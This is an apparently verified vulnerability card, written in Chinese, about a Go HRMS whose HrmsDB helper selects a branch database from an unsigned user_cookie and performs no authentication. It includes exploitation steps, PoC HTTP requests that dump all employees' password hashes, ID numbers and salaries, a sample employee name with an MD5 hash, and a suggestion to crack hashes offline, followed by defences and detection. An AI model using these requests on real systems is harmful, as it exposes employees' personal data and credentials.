---
id: web-golang-hrms-cookie-branch-db-selection-unauth-query
title: Go HRMS 用 user_cookie 第三段直接选库且不校验身份：构造 Cookie 未授权查询全员薪资、身份信息与口令哈希
type: scenario
domain: web
path: web/golang
technique: gin-cookie-branch-db-unauth-access
tags:
- golang
- gin
- gorm
- auth-bypass
- cookie
- unauth
- multi-tenant
- pii
- password-hash
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1032
  verified_at: '2026-12-10T07:42:47+08:00'
  notes: 已对照原文与图02/03/04/05/07核对：HrmsDB 读 user_cookie、strings.Split(cookie,_)[2] 作 branchId、fmt.Sprintf(hrms_%v) 拼库名后仅查 DbMapper 是否存在、失败才回 login.html，无任何用户身份/签名校验；handler.PasswordQuery 在 staffId=all 时经 buildPasswordQueryResult 直接查全员口令；图05 用 user_cookie=a_b_C001 请求 /password/query/all 得 200 且返回 staff_id H14774、staff_name 彭博荣、password 042bc7a8c065215844db0fead641f128（先小写），与卡内 PoC 逐字一致；图07 /staff/query/all 返回 identity_num/card_num/phone/email/base_salary 等 PII，与卡描述一致。dedup 除自匹配外均为 new/related（gorilla-sessions-empty-key 0.87、mkcms-cookie 0.85 等非同链）。受影响面扩散到所有 HrmsDB 调用点的说明与原文一致。未验证点：未实际请求目标；图01/06/08 未复核（账号/薪资/部门接口截图，与卡结论一致方向）。原文未标产品版本，affected_versions 不设置正确；无 sources/source_url。
url: /docs/web/golang/web-golang-hrms-cookie-branch-db-selection-unauth-query/
draft: false
kb_aliases:
- HRMS 未授权访问
- user_cookie 选库
- a_b_C001
- HrmsDB 不做用户验证
- Go HRMS cookie 绕过
- 多分支数据库越权查询
---

## 一句话结论

Go（Gin+GORM）HRMS 的公共取库函数 `HrmsDB` 只把 `user_cookie` 按 `_` 分割取第三段当 `branchId`、拼成 `hrms_<branchId>` 后检查 `DbMapper` 中该库是否存在，全程不校验用户身份与 Cookie 签名；攻击者构造 `user_cookie=a_b_C001` 即可未授权调用所有使用该函数的接口，批量拿到全员身份信息、薪资与口令哈希。

## 原理

- **鉴权被错放在"选库"逻辑里**：`HrmsDB(c *gin.Context)` 读 `user_cookie`，`strings.Split(cookie, "_")[2]` 当 `branchId`，`fmt.Sprintf("hrms_%v", branchId)` 得到库名，命中 `DbMapper` 就返回 `*gorm.DB`；失败才渲染 `login.html`。它验证的是"这个分支数据库存在"，而不是"请求者已登录/属于该分支"，于是 Cookie 只起到选择数据源的作用。
- **Cookie 无签名、无服务端绑定**：`user_cookie` 由三段任意字符串组成，前两段完全未使用，第三段是分支编号（如 `C001`、`C002`）；攻击者不需要密码、会话或签名，只要猜/枚举到分支编号就能拿到对应库句柄。
- **影响面随 helper 扩散**：凡是用 `HrmsDB(c)` 取库的 handler 全部继承这一缺陷——密码查询 `/password/query/:staff_id`、薪资 `/salary/query/...`、员工 `/staff/query/...`、部门 `/depart/query/...` 等；`staff_id=all` 分支直接 `Where("staff_id != 'root' and staff_id != 'admin'")` 查询全部普通员工记录。
- **数据为何敏感**：员工表包含姓名、身份证号、银行卡号、手机号、邮箱、学历、薪资基数/补贴/奖金；密码查询接口返回 32 位十六进制 MD5 口令哈希，可离线碰撞还原（原文未展开破解）。
- 多租户按分支分库（`hrms_<branchId>`）的设计本身不构成漏洞，漏洞在于租户/分支的选择来自不可信 Cookie 且与身份认证解耦。

## 触发条件

- 目标为使用该 `HrmsDB` 取库逻辑的 Go HRMS（Gin 路由，原文示例路径 `/password`、`/salary`、`/staff`、`/depart`）；
- 请求可携带任意 `user_cookie`，服务端不校验签名/会话；
- 知道或可枚举分支编号（`C001`、`C002` 等规律编号）；
- 对应 `hrms_<branchId>` 数据库已在 `DbMapper` 中（正常部署即存在）。

## 利用步骤

1. 登录页/前端 JS 或路由枚举确认接口清单；观察正常请求的 `user_cookie` 结构（形如 `x_y_C001`）。
2. 保持前两段任意，替换第三段为目标分支编号，构造 `Cookie: user_cookie=a_b_C001`。
3. 直接请求 `GET /password/query/all`，返回所有非 root/admin 员工的 `staff_id`、`staff_name`、`password`（MD5）。
4. 同法请求 `GET /salary/query/all`、`GET /staff/query/all`、`GET /depart/query/all` 拉取薪资、身份证/银行卡/手机号与部门数据；换 `C002` 等编号遍历其他分支。
5. 对拿到的 MD5 口令哈希离线碰撞，再用还原的口令尝试登录或复用。

## PoC

```http
GET /password/query/all HTTP/1.1
Host: target:8888
Cookie: user_cookie=a_b_C001

# 200 OK
# {"msg":[{"id":4,"staff_id":"H14774","staff_name":"彭博荣",
#          "password":"042bc7a8c065215844db0fead641f128"}, ...]}
```

```http
GET /staff/query/all HTTP/1.1
Host: target:8888
Cookie: user_cookie=a_b_C001

# 200 OK：staff_name/identity_num/card_num/phone/email/base_salary 等全员 PII
```

```http
GET /salary/query/all HTTP/1.1
Host: target:8888
Cookie: user_cookie=a_b_C001
```

## 变体与关联

- 同一 helper 缺陷会扩散到所有调用点：审计时以 `HrmsDB(` 为 sink 反查 handler，即可列出全部未授权接口。
- 关联 Gin 中间件认证缺陷（校验失败只 `return` 未 `c.Abort()`）——都是"鉴权没有真正阻断请求"的 Go Web 模式，但本卡根因是取库函数完全不校验身份。
- 变体：Cookie 直接携带用户 ID/角色（身份伪造）、Cookie 中 branchId 参与 SQL 拼接（若未参数化还可能注入）；本卡仅为选库越权。

## 检测与防御

- 防御：分支/租户归属必须来自服务端会话（登录后绑定），不能取自客户端 Cookie；`user_cookie` 加 HMAC 签名并校验过期；`HrmsDB` 前置认证中间件，未登录直接 401 并 `Abort`；敏感接口（密码、薪资、身份证）做二次鉴权与字段脱敏；分支编号用不可枚举的 UUID。
- 检测：无登录记录却携带 `user_cookie` 访问 `/password`、`/salary`、`/staff` 的 200 响应；同一来源短时间内遍历 `C001`、`C002`… 分支编号。
